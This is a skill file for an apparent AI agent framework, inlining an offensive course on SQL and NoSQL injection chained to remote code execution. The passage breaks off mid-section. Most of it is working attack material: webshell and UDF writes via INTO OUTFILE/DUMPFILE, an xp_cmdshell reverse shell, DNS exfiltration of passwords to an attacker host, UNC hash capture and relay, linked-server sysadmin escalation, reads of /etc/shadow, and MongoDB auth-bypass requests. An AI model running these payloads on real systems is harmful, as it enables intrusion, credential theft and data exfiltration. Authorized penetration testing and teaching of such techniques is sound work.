---
phase: "assess→exploit"
name: pt-injection-rce
description: SQL/NoSQL injection fundamentals, DBMS fingerprinting, privilege enumeration, stacked queries, time-based oracles and injection-to-RCE chains.
---

# pt-injection-rce — self-contained ARTEX topic skill

Source: ARTEX pentest references/injection-to-rce.md (inlined because worker sandboxes cannot read /app/skills).

# 💉 SQL & NoSQL Injection: Chain Attacks to RCE

## A Comprehensive Reference for Authorized Offensive Security Testing

> **Edition:** 2026 • **Duration:** 2-hour course • **Audience:** Pentesters, bug bounty hunters, red teamers
> **Focus:** Modern injection techniques that reliably chain to Remote Code Execution and full server compromise

---

## 📋 Table of Contents

```
MODULE 1 — Injection Foundations & Methodology
  1.1  The Universal SQLi → RCE Chain
  1.2  DBMS Fingerprinting
  1.3  Privilege Enumeration
  1.4  Stacked-Query Detection
  1.5  Injection Point Discovery
  1.6  Second-Order Injection Patterns

MODULE 2 — MySQL / MariaDB → RCE
  2.1  Preconditions — FILE privilege, secure_file_priv, plugin_dir
  2.2  INTO OUTFILE & DUMPFILE — webshell strategy
  2.3  UDF (User Defined Functions) — direct OS command exec
  2.4  LFI + Log Poisoning Chain
  2.5  Recon & File Reads
  2.6  Cloud-Managed Constraints — RDS/Aurora

MODULE 3 — MSSQL / SQL Server → RCE
  3.1  xp_cmdshell — re-enable and execute
  3.2  Blind RCE — certutil, DNS, SMB exfiltration
  3.3  OLE Automation, CLR Assembly, OPENROWSET
  3.4  Hash Capture via UNC
  3.5  Linked Server Crawling — lateral movement
  3.6  Azure SQL & RDS Constraints

MODULE 4 — NoSQL Injection Testing Workflow → RCE
  4.1  NoSQL Injection Fundamentals
  4.2  Methodology — Detection to Exploitation
  4.3  MongoDB — Operator Injection & Auth Bypass
  4.4  MongoDB — Server-Side JS & Library RCE
  4.5  Redis — CONFIG SET, MODULE LOAD, Replication
  4.6  Elasticsearch, CouchDB, Neo4j, Cassandra
  4.7  NoSQL Injection → RCE Decision Flowchart

MODULE 5 — SQLite & ORM Injection
  5.1  SQLite load_extension & ATTACH DATABASE
  5.2  ORM Injection — Django, Rails, Laravel, Sequelize
  5.3  GraphQL & JSON Body Injection

MODULE 6 — Modern WAF Bypass & Tooling
  6.1  Whitespace, Comments, Case Manipulation
  6.2  Encoding Chains
  6.3  Logic-Operator Time Payloads
  6.4  sqlmap Tamper Chains
  6.5  ghauri & Tool Selection Matrix

MODULE 7 — Real-World Case Studies
  7.1  MOVEit Transfer CVE-2023-34362
  7.2  FortiWeb CVE-2025-25257
  7.3  FortiClient EMS CVE-2023-48788
  7.4  Mongoose CVE-2024-53900 & CVE-2025-23061
  7.5  Django CVE-2024-42005
  7.6  CouchDB CVE-2017-12635
  7.7  RediShell CVE-2025-49844
  7.8  Bug Bounty Disclosures
  7.9  Cl0p APT MFT Campaign Timeline

APPENDICES
  A — Universal Detection Payloads
  B — Engine-Specific Cheatsheets (MySQL, MSSQL, SQLite)
  C — RCE Primitive Quick Reference
  D — WAF Bypass Payload Library
  E — sqlmap & ghauri Command Reference
  F — OOB Exfiltration Payloads
  G — NoSQL Tool Cheatsheets
  H — Glossary & Acronyms
```

---

## ⚖️ Legal & Ethical Notice

```
┌──────────────────────────────────────────────────────────────────┐
│  TECHNIQUES IN THIS DOCUMENT ARE FOR AUTHORIZED USE ONLY         │
├──────────────────────────────────────────────────────────────────┤
│                                                                  │
│  Acceptable contexts:                                            │
│    ✓ Bug bounty programs (within explicit scope)                 │
│    ✓ Penetration tests with signed authorization                 │
│    ✓ Red team engagements with documented ROE                    │
│    ✓ Your own systems / private offline lab VMs                  │
│                                                                  │
│  Unauthorized injection testing is a federal crime in most       │
│  jurisdictions (CFAA US, CMA UK, equivalents EU/APAC).           │
│                                                                  │
│  Every payload MUST be adapted per target:                       │
│    • Column counts, comment styles, quote escaping               │
│    • Path discovery, encoding, WAF tuning                        │
│    • Cleanup of webshells, UDFs, support tables                  │
│                                                                  │
└──────────────────────────────────────────────────────────────────┘
```

---

## 🎯 The Big Picture

```mermaid
flowchart TD
    Start([Single Injection Point]) --> Type{What's the goal?}

    Type -->|Data theft only| Data[UNION / blind boolean / time-based]
    Type -->|Full RCE| Chain[Engine-specific primitive chain]

    Chain --> Engine{DBMS or NoSQL?}

    Engine -->|MySQL/MariaDB| MY[FILE priv? writable path?]
    Engine -->|MSSQL| MS[sysadmin? xp_cmdshell?]
    Engine -->|SQLite| SQ[load_extension? writable FS?]
    Engine -->|MongoDB| MG[JS engine? Mongoose library?]
    Engine -->|Redis| RD[Unauth? CONFIG SET?]

    MY -->|Yes| MY1[INTO OUTFILE webshell OR UDF sys_exec]
    MS -->|Yes| MS1[xp_cmdshell OR CLR OR OLE]
    SQ -->|Yes| SQ1[load_extension .so/.dll OR ATTACH + cron]
    MG -->|Yes| MG1["$where JS exec OR Mongoose populate RCE"]
    RD -->|Yes| RD1[SSH key write OR MODULE LOAD OR RediShell]

    MY -->|No| Fall[Fallback path]
    MS -->|No| Fall
    SQ -->|No| Fall

    Fall --> F1[2nd-order SQLi]
    Fall --> F2[LFI + log poisoning]
    Fall --> F3[Config poisoning]
    Fall --> F4[OOB exfil → app-layer pivot]

    MY1 & MS1 & SQ1 & MG1 & RD1 --> Shell[Shell Achieved]
    F1 & F2 & F3 & F4 --> Shell

    Shell --> Post[Post-Exploitation]
    Post --> P1[Hash capture via UNC]
    Post --> P2[Linked server / dblink crawl]
    Post --> P3[Persistence: triggers, jobs, cron]
    Post --> P4[Data staging & exfil]

    style Shell fill:#dc2626,color:#fff
    style Chain fill:#7c3aed,color:#fff
    style Fall fill:#facc15,color:#000
```

### The Three Recon Realities

> **Reality 1 — Fingerprint and enumerate privileges FIRST.** Every minute spent on a payload that the current DB user can't execute is wasted.

> **Reality 2 — Stacked queries determine what's possible.** MSSQL almost always allows `;`. MySQL usually doesn't (mysqli connector). Your technique selection follows from this.

> **Reality 3 — Cloud-managed DBs are not on-prem.** AWS RDS strips `xp_cmdshell`. Adjust expectations and pivot to data theft or SSRF.

---

# 📘 MODULE 1 — Injection Foundations & Methodology

## 1.1 The Universal SQLi → RCE Chain

Every successful SQLi-to-RCE chain passes through five phases:

```mermaid
flowchart LR
    P1[Phase 1: DISCOVERY] --> P2[Phase 2: FINGERPRINT]
    P2 --> P3[Phase 3: PRIVILEGES]
    P3 --> P4[Phase 4: PRIMITIVE SELECTION]
    P4 --> P5[Phase 5: EXECUTION + POST-EX]

    P1 -.- D1["URL params, POST, headers,
    cookies, JSON, GraphQL,
    second-order sinks"]

    P2 -.- D2["Banner queries, error patterns,
    comment styles, function support"]

    P3 -.- D3["Current user, roles,
    FILE / sysadmin / superuser,
    stacked query support"]

    P4 -.- D4["Match privileges to
    engine-specific RCE technique,
    choose fallback if blocked"]

    P5 -.- D5["Drop webshell / reverse shell,
    hash capture, lateral movement,
    data exfiltration"]
```

```mermaid
sequenceDiagram
    participant T as Tester
    participant A as Application
    participant DB as Database
    participant FS as File System
    participant OS as Operating System

    T->>A: Probe injection point
    A->>DB: Concatenated SQL query
    DB-->>A: Reflects error / data / timing
    A-->>T: Confirmed injection

    T->>DB: SELECT @@version, current_user
    DB-->>T: Engine + user identified

    T->>DB: Check privileges (FILE/sysadmin)
    DB-->>T: Privilege confirmed

    T->>DB: Engine-specific RCE primitive
    DB->>FS: Write webshell / UDF / extension
    DB->>OS: Execute command
    OS-->>T: Shell / output returned

    Note over T,OS: Post-exploitation begins
```

## 1.2 DBMS Fingerprinting at Speed

| Engine | Version Probe | Comment Styles | Stacked Queries | Quote Char |
|--------|---------------|----------------|-----------------|------------|
| **MySQL/MariaDB** | `@@version`, `version()` | `-- ` (space!), `#`, `/**/` | Usually NO (mysqli) | `'` `"` `` ` `` |
| **MSSQL** | `@@version`, `SERVERPROPERTY('ProductVersion')` | `--`, `/**/` | YES | `'` |
| **SQLite** | `sqlite_version()` | `--`, `/**/` | Varies by binding | `'` `"` |

### Behavioral fingerprints when you can't run direct queries

```sql
-- Concatenation operator differences:
SELECT 'a' || 'b'              -- SQLite → 'ab'; MySQL (default) → 0
SELECT CONCAT('a','b')         -- MySQL/MSSQL → 'ab'
SELECT 'a'+'b'                 -- MSSQL → 'ab'

-- MySQL versioned comments (MySQL ONLY executes):
/*!50000 SELECT 1 */           -- MySQL executes; others error

-- Math operator behaviors:
SELECT 1/0                     -- MSSQL → error; MySQL → NULL
```

```mermaid
flowchart LR
    A[Test payload reflects?] --> B{Output type}
    B -->|Errors leak| C[Read banner from error]
    B -->|Boolean only| D["Use behavior diffs: 'a'||'b' results"]
    B -->|Time only| E[Use sleep variants: SLEEP / WAITFOR]
    B -->|No output| F[OOB via DNS: collaborator/interactsh]

    style C fill:#16a34a,color:#fff
    style F fill:#facc15,color:#000
```

## 1.3 Privilege Enumeration One-Liners

```sql
-- ═══ MySQL/MariaDB ═══
SELECT current_user(), @@version;
SELECT grantee, privilege_type FROM information_schema.user_privileges;
SELECT @@secure_file_priv, @@plugin_dir, @@datadir;

-- ═══ MSSQL ═══
SELECT SYSTEM_USER, @@VERSION;
SELECT IS_SRVROLEMEMBER('sysadmin');        -- 1 = jackpot
SELECT * FROM fn_my_permissions(NULL,'SERVER');

-- ═══ SQLite ═══
SELECT sqlite_version();
PRAGMA database_list;
SELECT * FROM pragma_compile_options;       -- look for ENABLE_LOAD_EXTENSION
```

### Privilege-to-RCE-path mapping

```mermaid
graph TD
    subgraph MySQL
        MF[FILE priv + secure_file_priv=''] --> MR1[INTO OUTFILE webshell]
        MF --> MR2[UDF sys_exec]
    end

    subgraph MSSQL
        MA[sysadmin role] --> MR3[xp_cmdshell]
        MA --> MR4[CLR Assembly]
        MA --> MR5[OLE Automation]
        MO[db_owner only] --> MR6[OPENROWSET file read]
    end

    subgraph SQLite
        SL[enable_load_extension] --> MR7[C extension RCE]
        SW[Writable filesystem] --> MR8[ATTACH + cron/SSH]
    end

    style MR1 fill:#16a34a,color:#fff
    style MR3 fill:#16a34a,color:#fff
    style MR7 fill:#16a34a,color:#fff
```

## 1.4 Stacked-Query Detection

```mermaid
graph TD
    A[Suspected SQLi] --> B["Try: '; WAITFOR DELAY '0:0:5' --"]
    B --> C{5-second delay?}
    C -->|Yes| D[Stacked queries supported]
    C -->|No| E[Single-statement only]

    D --> D1[MSSQL: full toolkit available]
    E --> E1["MySQL: UNION, inline, OOB only"]

    style D fill:#16a34a,color:#fff
    style E fill:#facc15,color:#000
```

## 1.5 Injection Point Discovery

```mermaid
mindmap
  root((Injection Surfaces))
    URL Parameters
      GET query strings
      Path segments
    POST Body
      Form data
      JSON values
      JSON KEYS
      XML/SOAP
    HTTP Headers
      X-Forwarded-For
      User-Agent
      Referer
      Authorization
      Custom X-* headers
    Cookies
      Session tokens
      Preference values
    Modern APIs
      GraphQL variables
      WebSocket frames
    File Metadata
      EXIF data
      Upload filenames
    Second-Order
      Data stored in request A
      Used in SQL in request B
```

### Time-based oracle template

```sql
-- MySQL
' AND IF(1=1, sleep(5), 0) --

-- MSSQL
'; IF (1=1) WAITFOR DELAY '0:0:5' --

-- SQLite (CPU-burn, no native sleep)
' AND 1=(WITH RECURSIVE r(i) AS (SELECT 0 UNION SELECT i+1 FROM r WHERE i<10000000) SELECT count(*) FROM r)--
```

## 1.6 Second-Order Injection Patterns

```mermaid
sequenceDiagram
    participant U as Attacker
    participant App as Application
    participant DB as Database

    Note over U,DB: Request 1 — STORAGE (sanitized at entry)
    U->>App: POST /register name = "'; WAITFOR DELAY '0:0:5'--"
    App->>DB: INSERT INTO users (name) VALUES (properly escaped)
    DB-->>App: Stored safely

    Note over U,DB: Request 2 — EXECUTION (no sanitization at sink)
    U->>App: GET /admin/audit
    App->>DB: SELECT name FROM users WHERE id=1
    DB-->>App: Returns stored value
    App->>DB: "EXEC('INSERT INTO audit VALUES (''' + name + ''')')"
    Note over App,DB: Payload fires inside dynamic SQL
    DB->>DB: 5-second delay confirms second-order SQLi
```

### Common second-order sinks

| Sink Type | Example |
|-----------|---------|
| Audit/log functions | Admin views user activity, username concatenated into EXEC() |
| Email template generation | Subject line built from stored data |
| Report generation | PDF/Excel exports build dynamic SQL |
| Cron jobs / scheduled tasks | Background processing of stored data |
| Admin panels | Different (sloppier) query construction |
| Statistics & analytics | Aggregation queries concatenate user fields |

---

# 📗 MODULE 2 — MySQL / MariaDB → RCE

## 2.1 Prerequisites: FILE Privilege & secure_file_priv

```mermaid
flowchart TD
    A[Want MySQL RCE] --> B{FILE privilege?}
    B -->|No| Dead1[Dead end — pivot to OOB/2nd-order]
    B -->|Yes| C{secure_file_priv?}

    C -->|NULL| Dead2[File ops disabled entirely]
    C -->|Set to specific dir| D[Writable only within that dir]
    C -->|Empty string| E[No restriction — writable anywhere]

    D --> F{Web root in that dir?}
    F -->|No| Dead3[Can write, but useless for webshell]
    F -->|Yes| G[INTO OUTFILE webshell possible]
    E --> G

    G --> H{Path discovery}
    H --> H1[/var/www/html/]
    H --> H2["C:\\xampp\\htdocs\\"]
    H --> H3[Find via @@datadir + LFI]

    style Dead1 fill:#dc2626,color:#fff
    style Dead2 fill:#dc2626,color:#fff
    style Dead3 fill:#dc2626,color:#fff
    style G fill:#16a34a,color:#fff
```

### Check the preconditions

```sql
SELECT user, file_priv FROM mysql.user WHERE user = CURRENT_USER();
SELECT @@secure_file_priv;       -- NULL = disabled; '' = no limit; '/path/' = restricted
SELECT @@datadir, @@version_compile_os;
```

### Web root path discovery

```sql
-- Read web server config
SELECT LOAD_FILE('/etc/apache2/sites-enabled/000-default.conf');
SELECT LOAD_FILE('/etc/nginx/sites-enabled/default');

-- Look at @@datadir (often near web root)
SELECT @@datadir;

-- Error message leakage
SELECT '' INTO OUTFILE '/x/y/z/sqli_test.txt';  -- error reveals directory context
```

## 2.2 INTO OUTFILE / DUMPFILE — Webshell Strategy

```mermaid
graph LR
    A[UNION SELECT] --> B[Payload]
    B --> C{Format}
    C -->|Text-based shell| D[INTO OUTFILE]
    C -->|Binary .so/.dll| E[INTO DUMPFILE]

    D --> F["Adds newlines — OK for text webshells"]
    E --> G["No formatting — byte-perfect for libraries"]

    F --> H[/var/www/html/shell.ext]
    G --> I["@@plugin_dir/evil.so"]

    style H fill:#16a34a,color:#fff
    style I fill:#16a34a,color:#fff
```

> **Strategy:** Use `INTO OUTFILE` to write a server-side script (matching the target stack — ASP, JSP, etc.) to the web root. Use `INTO DUMPFILE` for binary payloads like UDF `.so`/`.dll` files.

### Hex-encoded payloads (bypass quote filters)

```sql
-- Hex-encode the webshell payload to avoid quote characters
-- Then use DUMPFILE for byte-exact write:
' UNION SELECT 0x3C_HEX_ENCODED_PAYLOAD_3E
  INTO DUMPFILE '/var/www/html/images/icon.ext' -- -
```

### CHAR() construction (bypass all quote filters)

```sql
-- Build payload character by character using CHAR() + CONCAT()
' UNION SELECT CONCAT(
    CHAR(60,63),           -- opening tag
    CHAR(115,121,115),     -- function name
    CHAR(40,36,95),        -- arguments
    CHAR(41,59,63,62)      -- closing
  ),2,3 INTO OUTFILE '/var/www/html/x.ext' -- -
```

> 💡 **DUMPFILE vs OUTFILE:** `OUTFILE` adds newlines and formatting — fine for text shells. `DUMPFILE` writes bytes exactly as-is — required for binary `.so`/`.dll` libraries.

## 2.3 UDF (User Defined Functions) RCE

When `INTO OUTFILE` doesn't lead to a web-accessible directory, UDFs give you direct command execution inside MySQL.

```mermaid
sequenceDiagram
    participant T as Tester
    participant DB as MySQL
    participant PD as @@plugin_dir
    participant OS as OS Shell

    T->>DB: SELECT @@plugin_dir
    DB-->>T: /usr/lib/mysql/plugin/

    T->>DB: SELECT 0x... INTO DUMPFILE @@plugin_dir/evil.so
    DB->>PD: Write .so to plugin dir

    T->>DB: CREATE FUNCTION sys_exec RETURNS INTEGER SONAME 'evil.so'
    DB-->>T: Function registered

    T->>DB: SELECT sys_exec('reverse shell command')
    DB->>OS: Execute as MySQL user
    OS-->>T: Reverse shell

    Note over T,OS: MySQL UDF runs in DB server context
```

### Full UDF chain

```sql
-- Step 1: Confirm preconditions
SELECT @@plugin_dir;
SELECT @@version_compile_os;

-- Step 2: Write the compiled UDF library (hex blob from sqlmap)
SELECT 0x7f454c46...
  INTO DUMPFILE '/usr/lib/mysql/plugin/evil.so';

-- Step 3: Register the function
CREATE FUNCTION sys_exec RETURNS INTEGER SONAME 'evil.so';
CREATE FUNCTION sys_eval RETURNS STRING SONAME 'evil.so';

-- Step 4: Execute commands
SELECT sys_eval('id');

-- Step 5: Cleanup (always)
DROP FUNCTION sys_exec;
DROP FUNCTION sys_eval;
```

### sqlmap automated UDF

```bash
sqlmap -u 'https://target/page?id=1' --dbms=mysql --os-shell
```

> ⚠️ **Critical:** On Windows default installs, MySQL runs as **LocalSystem**. UDF RCE = instant SYSTEM-level shell.

## 2.4 LFI + Log Poisoning Chain

```mermaid
flowchart TD
    A[SQLi without FILE write to web root] --> B[Find LFI elsewhere in app]
    B --> C[Use SQLi to inject payload into a log file]
    C --> D[Apache access log via User-Agent header]
    D --> E["User-Agent: payload injected"]
    E --> F[LFI includes /var/log/apache2/access.log]
    F --> G[Server-side code executes — RCE achieved]

    style G fill:#16a34a,color:#fff
```

## 2.5 Recon & File Reads

```sql
SELECT LOAD_FILE('/etc/passwd');
SELECT LOAD_FILE('/var/log/auth.log');
SELECT LOAD_FILE('C:/Windows/win.ini');

-- Convert binary file to hex for exfiltration
SELECT HEX(LOAD_FILE('/etc/shadow'));

-- Read database files directly
SELECT LOAD_FILE(CONCAT(@@datadir, 'mysql/user.MYD'));
```

## 2.6 Cloud-Managed Constraints (RDS, Aurora)

```mermaid
flowchart TD
    A[AWS RDS / Aurora MySQL] --> B{What's blocked?}
    B --> B1["✗ secure_file_priv is set (not empty)"]
    B --> B2["✗ FILE privilege not granted"]
    B --> B3["✗ @@plugin_dir not writable"]
    B --> B4["✗ No UDF loading"]
    B --> B5["✗ INTO OUTFILE blocked"]

    A --> C{Pivot strategy}
    C --> C1["✓ Data theft (PII, secrets)"]
    C --> C2["✓ App-layer SSRF via controllable strings"]
    C --> C3["✓ Credential harvesting → AWS API access"]

    style B1 fill:#dc2626,color:#fff
    style C1 fill:#16a34a,color:#fff
```

---

# 📙 MODULE 3 — MSSQL / SQL Server → RCE

MSSQL is the most reliable RCE-via-SQLi target when stacked queries are available and the user is `sysadmin`.

## 3.1 xp_cmdshell — The Classic

```mermaid
flowchart LR
    A[SQLi confirmed] --> B{sysadmin?}
    B -->|No| Skip[Skip to 3.3 alternatives]
    B -->|Yes| C{xp_cmdshell enabled?}

    C -->|Yes| Exec["EXEC xp_cmdshell 'whoami'"]
    C -->|No| Enable[Re-enable via sp_configure]

    Enable --> Adv["sp_configure 'show advanced',1 RECONFIGURE"]
    Adv --> XP["sp_configure 'xp_cmdshell',1 RECONFIGURE"]
    XP --> Exec

    Exec --> Out{Output reflected?}
    Out -->|Yes| Done[Direct shell access]
    Out -->|No| Blind[Module 3.2: blind exfil]

    style Done fill:#16a34a,color:#fff
    style Skip fill:#facc15,color:#000
```

### The full re-enable + execute sequence

```sql
-- Step 1: Check sysadmin
SELECT IS_SRVROLEMEMBER('sysadmin');

-- Step 2: Re-enable if needed
EXEC sp_configure 'show advanced options', 1; RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE;

-- Step 3: Execute
EXEC xp_cmdshell 'whoami';

-- Step 4: Reverse shell (PowerShell base64)
EXEC xp_cmdshell 'powershell -nop -w hidden -enc <BASE64_ENCODED>';

-- Step 5: Cleanup
EXEC sp_configure 'xp_cmdshell', 0; RECONFIGURE;
EXEC sp_configure 'show advanced options', 0; RECONFIGURE;
```

## 3.2 Blind RCE: Output Exfiltration

```mermaid
graph TD
    A[xp_cmdshell runs blind] --> B{Egress allowed?}

    B -->|HTTP outbound| C[certutil base64 exfil]
    B -->|DNS only| D[DNS-based exfil via nslookup]
    B -->|SMB/UNC| E[xp_dirtree to attacker share]
    B -->|None| F[Time-based bit exfil]

    style C fill:#16a34a,color:#fff
    style D fill:#facc15,color:#000
    style F fill:#dc2626,color:#fff
```

### Method 1: DNS exfil (most reliable through tight firewalls)

```sql
DECLARE @data varchar(255);
SET @data = (SELECT TOP 1 password FROM users WHERE id=1);
EXEC xp_cmdshell 'nslookup ' + @data + '.attacker.oast.fun';
```

### Method 2: SMB share (captures NetNTLMv2)

```sql
EXEC master..xp_dirtree '\\10.10.14.10\share';
```

### Method 3: Time-based bit exfiltration (last resort)

```sql
IF (SUBSTRING((SELECT password FROM users WHERE id=1),1,1) = 'a')
  WAITFOR DELAY '0:0:5';
```

## 3.3 Alternatives: OLE, CLR, OPENROWSET

```mermaid
flowchart TD
    A[xp_cmdshell unavailable] --> B{Try alternatives}

    B --> C[OLE Automation Procedures]
    B --> D[CLR Assembly Loading]
    B --> E[OPENROWSET BULK]

    C --> C1["sp_OACreate 'WScript.Shell'"]
    C1 --> C2["Method call: Run/Exec"]

    D --> D1[Compile .NET DLL]
    D1 --> D2[Convert to hex blob]
    D2 --> D3[CREATE ASSEMBLY FROM 0x...]
    D3 --> D4[CREATE PROCEDURE bound to method]
    D4 --> D5[EXEC procedure]

    E --> E1[OPENROWSET BULK file read]

    style D fill:#7c3aed,color:#fff
```

### OLE Automation

```sql
EXEC sp_configure 'Ole Automation Procedures',1; RECONFIGURE;
DECLARE @s INT;
EXEC sp_OACreate 'WScript.Shell',@s OUT;
EXEC sp_OAMethod @s,'Run',NULL,'cmd.exe /c whoami > C:\Windows\Temp\out.txt';
```

### CLR Assembly (EDR-friendlier, no xp_cmdshell audit trail)

```sql
EXEC sp_configure 'clr enabled',1; RECONFIGURE;
CREATE ASSEMBLY [my_clr] FROM 0x4D5A... WITH PERMISSION_SET = UNSAFE;
CREATE PROCEDURE sp_clr_exec AS EXTERNAL NAME [my_clr].[StoredProcedures].[Exec];
EXEC sp_clr_exec;
```

### OPENROWSET file read

```sql
SELECT * FROM OPENROWSET(BULK N'C:\inetpub\wwwroot\web.config', SINGLE_CLOB) AS x;
```

## 3.4 Hash Capture via UNC

```mermaid
sequenceDiagram
    participant T as Tester
    participant DB as MSSQL Server
    participant R as Responder 10.10.14.10

    Note over T,R: Responder running, listening for SMB auth
    T->>DB: EXEC xp_dirtree '\\10.10.14.10\share\x'
    DB->>R: SMB connect to share
    R->>DB: NTLM challenge
    DB->>R: NTLM response (NetNTLMv2 of service account)
    R-->>T: Hash logged
    Note over T,R: Offline crack or ntlmrelayx
```

### Trigger commands

```sql
EXEC master..xp_dirtree '\\10.10.14.10\share\x';
EXEC master..xp_fileexist '\\10.10.14.10\share\x';
BULK INSERT [table] FROM '\\10.10.14.10\share\x.txt';
```

### Receiving end

```bash
sudo responder -I eth0                                    # Capture hashes
impacket-ntlmrelayx -t smb://internal-server -smb2support  # Relay
hashcat -m 5600 hashes.txt rockyou.txt                     # Crack
```

## 3.5 Linked Server Crawling

```mermaid
graph LR
    A[SQL01 — Initial foothold] -->|OPENQUERY| C[SQL02 — Different domain]
    C -->|EXECUTE AT| D[SQL03 — Production]
    D -->|EXECUTE AT| E[SQL04 — DMZ-isolated]

    style A fill:#1e40af,color:#fff
    style E fill:#dc2626,color:#fff
```

```sql
-- Enumerate linked servers
SELECT name, product, provider, data_source FROM sys.servers WHERE is_linked = 1;

-- One-hop command execution
EXEC('EXEC xp_cmdshell ''whoami''') AT [SQL02];

-- Multi-hop sysadmin escalation
EXECUTE('EXECUTE(''sp_addsrvrolemember ''''hacker'''',''''sysadmin'''' '') AT "SQL03"') AT "SQL02";
```

## 3.6 Azure SQL & RDS Constraints

| Feature | Azure SQL (PaaS) | AWS RDS | Azure Managed Instance |
|---------|-------------------|---------|----------------------|
| xp_cmdshell | ✗ Removed | ✗ Not supported | Locked |
| CLR UNSAFE | ✗ | CLR SAFE only | Limited |
| OLE Automation | ✗ | ✗ | Limited |
| T-SQL injection | ✓ Data theft | ✓ Data theft | ✓ Data theft |

**Pivot strategy:** Data theft via UNION/blind → credential harvesting → cloud API access.

---

# 🍃 MODULE 4 — NoSQL Injection Testing Workflow → RCE

## 4.1 NoSQL Injection Fundamentals

NoSQL injection differs from SQL injection: there are no standardized query languages, and each database has its own operator syntax and execution model.

```mermaid
mindmap
  root((NoSQL Injection))
    Operator Injection
      $ne, $gt, $lt
      $regex, $in
      $exists
    JavaScript Injection
      $where clauses
      $function aggregation
      $accumulator
    Library-Level RCE
      Mongoose populate match
      sift local eval
    Command Injection
      Redis CONFIG SET
      Redis MODULE LOAD
      CouchDB query_server
    Deserialization
      BSON manipulation
      Protocol-level attacks
```

### Key differences from SQL injection

| Aspect | SQL Injection | NoSQL Injection |
|--------|--------------|-----------------|
| Query language | Standardized SQL | Varies per DB (JSON operators, Cypher, etc.) |
| Primary vector | String concatenation | Object/operator injection |
| Auth bypass | `' OR 1=1--` | `{"$ne": null}` |
| Data extraction | UNION SELECT | Blind regex iteration |
| RCE path | DB features (FILE, xp_cmdshell) | JS engine, library bugs, CONFIG abuse |

## 4.2 NoSQL Injection Testing Methodology

```mermaid
flowchart TD
    Start([Target Application]) --> R1[Step 1: Identify NoSQL Backend]

    R1 --> R1a[Error messages mentioning MongoDB/Redis/Couch]
    R1 --> R1b[Response headers and fingerprints]
    R1 --> R1c[Port scanning: 27017, 6379, 5984, 7474]
    R1 --> R1d[Technology stack indicators: Node.js, MEAN, etc.]

    R1a & R1b & R1c & R1d --> R2[Step 2: Test for Operator Injection]

    R2 --> R2a["Send: {param: {$ne: null}}"]
    R2 --> R2b["Send: {param: {$gt: ''}}"]
    R2 --> R2c["Send: {param: {$regex: '.*'}}"]

    R2a & R2b & R2c --> R3{Behavior change?}

    R3 -->|Yes| R4[Step 3: Classify Injection Type]
    R3 -->|No| R5[Step 3b: Test JS Injection]

    R5 --> R5a["Send: {$where: 'sleep(5000)'}"]
    R5 --> R5b["Send: {$where: 'this.a==this.a'}"]

    R4 --> R4a{What can you control?}

    R4a -->|Operators only| R6[Auth bypass + blind extraction]
    R4a -->|JS execution| R7[Direct code execution]
    R4a -->|Library match| R8[Mongoose populate RCE]

    R6 --> R9[Step 4: Extract Data via $regex]
    R7 --> R10[Step 4: Attempt RCE via JS Engine]
    R8 --> R11["Step 4: Exploit CVE-2024-53900"]

    R9 & R10 & R11 --> R12[Step 5: Escalate to RCE]

    R12 --> R12a{RCE path available?}
    R12a -->|Direct JS RCE| Shell[Shell Achieved]
    R12a -->|Library RCE| Shell
    R12a -->|No direct RCE| R13[Pivot: credentials → app-layer chain]

    R13 --> R13a[Extract admin creds from DB]
    R13a --> R13b[Login as admin]
    R13b --> R13c[Exploit admin functionality for RCE]
    R13c --> Shell

    style Shell fill:#dc2626,color:#fff
    style R7 fill:#16a34a,color:#fff
    style R8 fill:#7c3aed,color:#fff
```

### Testing checklist

```
┌──────────────────────────────────────────────────────────┐
│   NOSQL INJECTION TESTING CHECKLIST                      │
├──────────────────────────────────────────────────────────┤
│                                                          │
│  □ Identify backend technology (MongoDB/Redis/Couch)     │
│  □ Test operator injection on ALL input parameters       │
│  □ Test both JSON body AND form-encoded variants         │
│  □ Check for $where / JS injection                       │
│  □ Test Mongoose populate match if Node.js target        │
│  □ Enumerate: version, auth status, config               │
│  □ Attempt blind data extraction via $regex              │
│  □ Check for server-side JavaScript engine               │
│  □ Test Redis: CONFIG GET, INFO server                   │
│  □ Map path to RCE (JS engine → library → config)       │
│  □ Document all findings with reproduction steps         │
│                                                          │
└──────────────────────────────────────────────────────────┘
```

## 4.3 MongoDB — Operator Injection & Auth Bypass

```mermaid
flowchart TD
    A[MongoDB injection point] --> B{What's the goal?}

    B -->|Auth bypass| C[Operator injection]
    B -->|Data extraction| D[Blind boolean / regex]
    B -->|RCE| E{JS engine accessible?}

    C --> C1["{password: {$ne: null}}"]
    C --> C2["password[$ne]=anything"]

    D --> D1["{password: {$regex: '^a'}}"]
    D --> D2[Iterate chars via binary search]

    E -->|"$where on MongoDB <7.0"| F[Direct JS execution]
    E -->|Mongoose populate match| G[CVE-2024-53900 library RCE]
    E -->|None| I[No direct JS RCE — pivot to data theft]

    style F fill:#16a34a,color:#fff
    style G fill:#7c3aed,color:#fff
    style I fill:#facc15,color:#000
```

### Operator injection payloads

```bash
# Form-encoded (PHP / Node Express)
curl -X POST 'https://target/login' -d 'username=admin&password[$ne]=x'
curl -X POST 'https://target/login' -d 'username[$gt]=&password[$gt]='

# JSON body
curl -X POST 'https://target/api/login' \
  -H 'Content-Type: application/json' \
  -d '{"username":"admin","password":{"$ne":"x"}}'
```

### Blind data extraction via $regex

```mermaid
flowchart LR
    A["Test: {password: {$regex: '^a'}}"] --> B{Match?}
    B -->|Yes| C["Narrow: '^a[a-m]'"]
    B -->|No| D["Try: '^b'"]

    C --> E{Match?}
    E -->|Yes| F["Continue: '^aa', '^ab'..."]
    E -->|No| G["Try: '^a[n-z]'"]

    F --> H[Character confirmed — move to next position]

    style H fill:#16a34a,color:#fff
```

### $where direct JS execution (MongoDB <7.0)

```javascript
// When $where is allowed:
{"$where": "sleep(5000); return true"}     // timing oracle
{"$where": "function(){ return true }()"}  // boolean oracle
```

> ⚠️ **MongoDB 7.0+:** Server-side JavaScript is **disabled by default** (`--noscripting`). `$where`/`$function`/`$accumulator` are **deprecated in 8.0**. The action shifted to library bugs.

## 4.4 MongoDB — Server-Side JS & Library RCE

### Mongoose CVE-2024-53900 / CVE-2025-23061 — The Headline NoSQL RCE

```mermaid
sequenceDiagram
    participant U as Attacker
    participant App as Node.js App
    participant M as Mongoose
    participant Sift as sift (local eval)
    participant DB as MongoDB

    U->>App: GET /posts?match={"$where":"JS_PAYLOAD"}
    App->>M: Blog.find().populate({path:'author', match:req.query.match})

    Note over M: Mongoose forwards user object to populate's match
    M->>Sift: Apply match filter locally on populated docs
    Note over Sift: $where evaluated by sift in Node process
